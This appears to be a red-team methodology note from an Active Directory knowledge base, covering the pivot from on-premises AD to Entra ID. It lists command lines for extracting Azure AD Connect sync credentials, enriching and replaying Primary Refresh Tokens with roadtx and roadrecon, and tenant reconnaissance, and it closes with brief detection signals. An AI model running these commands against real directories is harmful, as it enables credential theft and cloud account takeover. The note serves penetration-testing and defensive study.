---
note_id: AD-P7
title: "Cross-Forest / Hybrid / Cloud Pivot"
type: phase_moc
impact_tier: moc
canvas_node_id: 7a92a509734d
tags: [active-directory, phase-moc]
aliases: ["Cross-Forest / Hybrid / Cloud Pivot"]
---

# Cross-Forest / Hybrid / Cloud Pivot

---

### Objective
On-prem ↔ Entra ID pivot.

### Attack surface
**Azure AD Connect** (connector account with replication rights), **PRT theft**, **seamless SSO**, **passkey replay**, **token replay to Graph**.

### Exhaustive commands
```bash
# ── AAD Connect credential extraction ────────────────────────────────
python3 adconnectdump.py corp.local/admin:'Password123!'@10.10.10.5
Import-Module AADInternals
Get-AADIntSyncCredentials

# ── PRT enrichment and replay ─────────────────────────────────────────
roadtx prtenrich -c prt.json -r refresh_token.json
roadrecon auth --prt prt.json
roadrecon gather

# ── Azure recon ───────────────────────────────────────────────────────
roadrecon auth -u admin@corp.onmicrosoft.com -p 'Password123!'
roadrecon gather
```

### Detection
Entra sign-in from atypical ASN, PRT issuance anomalies, AAD Connect service account logons.

---

## Connections
- **Parent MOC:** [[07 - Cross-Forest, Hybrid & Cloud Pivot]]
- **Upstream / Prerequisites:** [[06 - Domain Persistence & Dominance]] *(Stage 6 -> 7)*

### Techniques in This Phase
- [[Entra Connect credential extraction]] (`AD-7-01`) `(Tier-0)`
- [[Inter-forest trust-ticket abuse]] (`AD-7-02`)
- [[Pass-the-passkey]] (`AD-7-03`)
- [[Entra ID PRT pivoting]] (`AD-7-04`)
- **Visual Map:** [[AD.canvas]]
